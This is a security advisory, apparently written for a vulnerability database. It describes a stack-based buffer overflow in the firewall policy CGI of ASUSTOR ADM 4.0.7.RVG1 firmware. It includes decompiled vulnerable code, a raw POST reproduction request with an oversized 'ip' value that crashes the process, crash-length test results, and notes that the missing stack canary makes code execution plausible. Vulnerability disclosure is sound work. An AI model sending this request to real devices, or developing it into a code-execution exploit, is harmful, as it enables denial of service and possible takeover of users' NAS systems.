# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 Stack-based Buffer Overflow (CWE-121)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: Stack-based Buffer Overflow (CWE-121)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A stack-based buffer overflow vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The firewall policy handler /portal/apis/settings/firewall.cgi accepts the "ip" parameter on its act=set&tab=policy action and copies it with strcpy() into a 16-byte stack buffer without any address validation; the handler does not import the IP validation helpers used by the sibling defender module. The value is copied before the policy parameters are parsed, so a request whose ip parameter is 2000 bytes long overruns dest[16] and the adjacent policy structures and reaches the saved return address. Reproduction: log in as the administrator and POST /portal/apis/settings/firewall.cgi?sid=<sid> with act=set&tab=policy&oldaction=0&name=a&newname=b&action=1&ipmode=1&portmode=3&ip=AAAA...(2000 bytes); the CGI process terminates with SIGSEGV (the web server returns HTTP 500), while values up to 1800 bytes return {"success": false, "error_code": 5302, "error_msg": "bad parm"}. The binary is built without a stack canary, so the overwrite includes the saved return address and is a code-execution primitive. The immediate demonstrated impact is a denial of service of the management CGI process. Proposed CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (4.9).
```

---

## Technical Disclosure

### Summary

The ADM firewall policy management endpoint `/portal/apis/settings/firewall.cgi` copies the
request-supplied `ip` value into a fixed 16-byte stack buffer using `strcpy()` before validating or
parsing the remaining policy fields. No length or format validation is performed in the CGI. Values
longer than the buffer overwrite the adjacent policy structure and, at approximately 1900 bytes,
the saved return address. The process crashes with SIGSEGV for a 2000-byte value; because the
binary has no stack protector and no address-space mitigation inside the CGI, the overwrite is a
controllable stack corruption primitive.

### Affected Product

- Vendor: ASUSTOR
- Product: AS1004T (4-bay ARM NAS, Marvell Armada 370)
- Firmware: ADM **4.0.7.RVG1** (2024-07-16), image `ARM_4.0.7.RVG1.img`,
  SHA-256 `20f3fcd0090bb50d472105add1a432ede95a5dbcdcb8c63d32089a4668b60b85`
- Component: `/usr/builtin/webman/portal/apis/settings/firewall.cgi` (ARM32 EABI5, stripped)
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

- Type: stack-based buffer overflow (**CWE-121**), unchecked copy (**CWE-120**)
- Entry point: `POST /portal/apis/settings/firewall.cgi`, `act=set`, `tab=policy`
- Authentication: `O_CGI_AGENT::Revive_Session(agent)` (no-argument overload =
  `Revive_Session(agent, 1)`), i.e. administrator membership is required
- Vulnerable function: `sub_12838` (0x12838) of `firewall.cgi`
- Sink: `strcpy(dest, v15)` where `dest` is `char[16]`

```c
/* firewall.cgi, sub_12838 */
char dest[16];      /* [sp+100h] [bp-7A4h] */
char v38[12];       /* [sp+110h] [bp-794h] */
_DWORD v39[33];     /* [sp+11Ch] [bp-788h] */
...
v6 = (const char *)O_CGI_AGENT::Get_Param(a1, "ipmode");
if ( !v6 )
  goto LABEL_17;
...
if ( v35 )          /* ipmode != 0 */
{
  v15 = (const char *)O_CGI_AGENT::Get_Param(a1, "ip");
  if ( !v15 )
    goto LABEL_31;
  strcpy(dest, v15);          /* unbounded copy into char[16] */
  if ( v35 == 2 )
  {
    v29 = (const char *)O_CGI_AGENT::Get_Param(a1, "subnet");
    ...
    strcpy(v38, v29);         /* second unbounded copy into char[12] */
  }
}
```

The `portmode` check that rejects malformed policy requests happens after the copies, so the
overflow occurs before the handler returns `"bad parm"`. The binary uses the ARM EABI calling
convention without a stack canary (`__stack_chk_fail` is not imported), so the saved return address
lies directly after the overwritten locals.

### Authentication Requirements and Attack Conditions

- The attacker must hold an administrator session on the ADM portal.
- Network access to the ADM HTTP/HTTPS port is required.
- No firewall policy, interface or network configuration is needed; the copy happens as soon as
  `ipmode` is non-zero and `ip` is present.
- The immediate demonstrated effect is a crash of the CGI process (denial of service). The same
  overwrite is a controlled stack corruption, so code execution is possible in principle but was
  not demonstrated in this research.

### Proof of Concept and Reproduction

The complete raw request is in `poc-request.txt` (the `ip` value is 2000 ASCII "A" characters).

1. Log in as the administrator and keep the session id.
2. Send the policy request with the oversized `ip`:

   ```
   POST /portal/apis/settings/firewall.cgi?sid=<sid>
   Content-Type: application/x-www-form-urlencoded

   act=set&tab=policy&oldaction=0&name=a&newname=b&action=1&ipmode=1&portmode=3&ip=AAAA...(2000)
   ```

3. Observed result: the CGI process terminates with SIGSEGV and lighttpd returns HTTP 500. With
   64, 128, 256, 512, 1024, 1536 or 1800 bytes of `ip` the handler returns
   `{"success": false, "error_code": 5302, "error_msg": "bad parm"}` and the process exits
   normally, showing that the crash is caused by the length of the copy.

### Observed Results and Evidence

Direct execution of the original CGI binary in a rehosted ADM 4.0.7.RVG1 environment (ARM
user-mode emulation) with the administrator session produced:

```
ip length   exit status / output
64          74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
128         74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
256         74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
512         74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
1024        74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
1536        74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
1800        74  { "success": false, "error_code": 5302, "error_msg": "bad parm" }
2000        SIGSEGV (signal 11), no output
2100        SIGSEGV (signal 11), no output
```

Over HTTP the crash surfaces as HTTP/1.1 500 Internal Server Error.

### Security Impact

A malformed administrative request crashes the firewall management CGI process. More importantly,
the unbounded copy into a stack frame without stack protection gives an attacker who holds an
administrator session a controlled stack overwrite that can redirect execution. The administrator
role is documented as a management role; a memory-corruption primitive in a root CGI weakens the
boundary between the web management layer and the operating system and can be chained with session
theft or CSRF. The demonstrated impact is denial of service of the management service.

### CWE and CVSS Vector

- CWE-121: Stack-based Buffer Overflow
- CWE-120: Buffer Copy without Checking Size of Input
- CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:N/A:H (4.9)

### Related CVEs / Novelty Analysis

- Searched the ASUSTOR security advisory index (AS-2021-001 through AS-2026-011) and the CVE records
  referenced from it. None describes the firewall policy handler or an overflow in `firewall.cgi`;
  the published ADM issues cover certificate validation, XSS, configuration-file injection, the
  PPTP VPN client command injection (CVE-2026-6644), the AD Domain join file-write issue
  (CVE-2026-24936) and FTP Backup issues (CVE-2026-3100, CVE-2026-3179).
- No public report describing a buffer overflow in the ADM firewall policy `ip` parameter was
  found.

### Suggested Remediation

- Replace the `strcpy` calls with bounded copies and validate the address with the existing
  `Is_Valid_Ipv4_Addr`/`Is_Valid_Ipv4_Mask` helpers before any copy.
- Reject requests whose `ip`/`subnet` values exceed the textual maximum length of an IPv4 address
  or CIDR mask.
- Build the management CGI binaries with stack protection and other compiler hardening.
- Run the management CGI processes under an unprivileged service account.

### Disclosure Status

- Vendor notification: not yet sent for this report.
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
